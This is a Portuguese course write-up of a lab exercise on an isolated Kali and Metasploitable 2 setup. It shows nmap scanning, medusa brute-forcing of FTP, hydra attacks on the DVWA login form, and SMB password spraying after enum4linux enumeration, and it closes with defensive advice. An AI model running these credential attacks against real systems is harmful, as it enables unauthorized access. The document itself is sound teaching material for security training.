# Simulando um ataque com medusa e hydra | Desafio DIO, Cibersegurança

## Configurando o ambiente

Para fazer esse desafio vamos precisar configurar um ambiente com duas máquinas virtuais que não tenham acesso a internet, para isso vamos precisar das três ferramentas:

1. VirtualBox
2. Kali Linux
3. Metaexploitable 2

### Baixando o VirtualBox

Para baixar o VirtualBox no Arch, basta executar o comando:

`sudo pacman -S virtualbox`

### Criando uma máquina virtual a partir de uma ISO

1. Baixe a imagem ISO do [Kali](https://www.kali.org/)

2. Clique no ícone de novo.

![Menu do VirtualBox](./Images/captura-01.png)

3. Coloque um nome para máquina virtual, depois selecione o linux como sistema operacional, e a distribuição Ubuntu e seleciona finalizar.

![Menu de criação da VM](./Images/captura-02.png)

4. Clique no botão de configurações e depois e depois armazenamento, seleciona a imagem ISO baixada.

![Menu de configuração da VM](./Images/captura-03.png)

![Menu de armazenamento](./Images/captura-04.png)

5. Depois selecione a placa de rede **host-only** e depois de ok.

![Selecionando placa de rede](./Images/captura-05.png)

### Criando uma máquina virtual a partir de um disco virtual

1. Baixe o [Metasploitable 2](https://sourceforge.net/projects/metasploitable2/)

2. Extraia o arquivo

3. Crie uma nova máquina e selecione \_other linux_ao invés de Ubuntu

4. Selecione _Utilizar um disco rígido existente_, depois em acrescentar e seleciona o arquivo `.vmdk` na pasta extraída ![Selecionando disco virtual](./Images/captura-06.png)

## Preparando o primeiro ataque

Com as duas máquinas virtuais configuradas, basta ligá-las, no Kali basta seguir a instalação normal. Já no Metaexploitable, como se trata de uma máquina pré configurada, já tem um usuário.

| Usuário  | Senha    |
| -------- | -------- |
| msfadmin | msfadmin |

### Mapeando a rede

A primeira etapa é descobrir os hosts disponíveis na rede, para isso podemos usar o **Nmap**.

#### Descobrindo a rede local

Para isso podemos usar o comando `ip a`

![Usando o comando ip a](./Images/captura-07.png)

Com o endereço da rede local encontrado, podemos rodar o comando `nmap 192.168.1.0/24`

![Usando nmap](./Images/captura-08.png)

Foram encontrado 4 hosts na rede, podemos ver que a host **192.168.1.4** está com várias portas abertas, podemos obter um diagnóstico mais detalhado com o comando `nmap -sV -p 21-8200 192.168.1.4`, também pode salvar a saída do comando em um arquivo `.txt` para não ter que escanear toda hora.

![Saída com mais detalhes](./Images/captura-09.png)

### Criando uma wordlist para teste

Vamos criar duas listas simples contento usuários e senhas com os comandos:

`echo -e "user\nmsfadmin\nadmin\nroot" > ~/Desktop/users.txt`

`echo -e "123456\npassword\nqwerty\nmsfadmin" > ~/Desktop/pass.txt`

#### Onde essas informações podem ser achadas

Em um cenário real, o invasor teria uma lista com milhares de usuários e senhas, tendo como fonte os nomes e senhas mais comuns, e credenciais vazadas anteriormente.

### Simulando o primeiro ataque

Quando mapeamos a rede vimos que o serviço FTP estava aberto, vamos tentar conseguir uma credencial usando a wordlist que acabamos de criar com o comando:

`medusa -h 192.168.1.4 -U ~/Desktop/users.txt -P ~/Desktop/pass.txt -M ftp`

![Usando o comando medusa](./Images/captura-10.png)

Depois de testar algumas combinações de usuários e senhas, eventualmente ele chega na combinação correta, e com isso podemos realizar o login no serviço FTP.

### Simulando o segundo ataque

No segundo teste, vamos conseguir uma credencial de uma aplicação web, e o primeiro passo é entender o método de validação do formulário de login, a aplicação para teste é **http://192.168.1.4/dvwa/login.php** (lembrando que esta aplicação está rodando em um ambiente confinado).

Depois de abrir o site, abra o menu de desenvolvedor, no caso do firefox `Ctrl Shift i`. Selecione a aba network, e tente fazer um login com senha e usuários aleatórios.

![Investigando o site alvo](./Images/captura-11.png)

Com isso podemos saber que o tipo e estrutura do formulário, também descobrimos a mensagem de falha de login. Com essas informações podemos usar o **Hydra** para realizar o ataque com o comando:

`hydra -L ~/Desktop/users.txt -P ~/Desktop/pass.txt -F 192.168.1.4 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed`

![Usando o comando hydra](./Images/captura-12.png)

Depois e achar o login correto, o comando para e retorna o resultado.

![Login efetuado](./Images/captura-13.png)

### Simulando o terceiro ataque

No terceiro teste, vamos conseguir a credencial de um usuário em um servidor SMB através do uso da técnica password spraying. A primeira coisa que deve ser feita é a enumeração do servidor, podemos fazer isso com o seguinte comando:

`enum4linux -a 192.168.1.4 | tee ~/Desktop/enum4_output.txt`

Podemos ler esse arquivo com o comando `less`, assim podemos achar os usuários desse sistema.

![Lendo o arquivo com os dados da enumeração](./Images/captura-14.png)

A partir disso podemos criar uma lista com alguns dos usuários listados, e uma lista com senhas comuns.

`echo -e "user\nmsfadmin\nservice" > ~/Desktop/smb_users.txt`

`echo -e "password\n123456\nWelcome123\nmsfadmin" > ~/Desktop/senhas_spray.txt`

Com isso podemos usar a ferramenta medusa, mas dessa vez configurado para usar a técnica de password spraying, invés de um brute foce normal:

`medusa -h 192.168.1.4 -U ./Desktop/smb_users.txt -P ./Desktop/senhas_spray.txt -M smbnt -t 2 -T 50`

![Resultado do comando medusa](./Images/captura-15.png)

O resultado retornou uma das tentativas de login como sucedida, com isso podemos realizar o login pelo SMB.

![Login realizado pelo protocolo SMB](./Images/captura-16.png)

## Conclusões

A principal conclusão desse ambiente simulado, é que o ponto crítico de um ambiente seguro são as boas práticas, pois mesmo com falhas em vários aspectos, as invasões poderiam ser evitadas caso o usuário usasse senhas fortes com trocas periódicas e autentificação multi fator, pois assim dificultaria o processo de brute force por conter senhas longas e imprevisíveis e recentes (evitando que use uma senha antiga que foi vazada), e mesmo se conseguisse acesso a senha, não teria acesso a autentificação multi fator.

Porém os sistemas e os responsáveis pela manutenção de um sistema devem ter a atenção redobrada, pois é deles a responsabilidade de criar camadas de segurança. Como deixar serviços não utilizados com portas fechadas, criar um limite de tentativas, criar sistemas que exigem e validam se uma senha é forte, e testar de forma periódica as boas práticas da equipe.
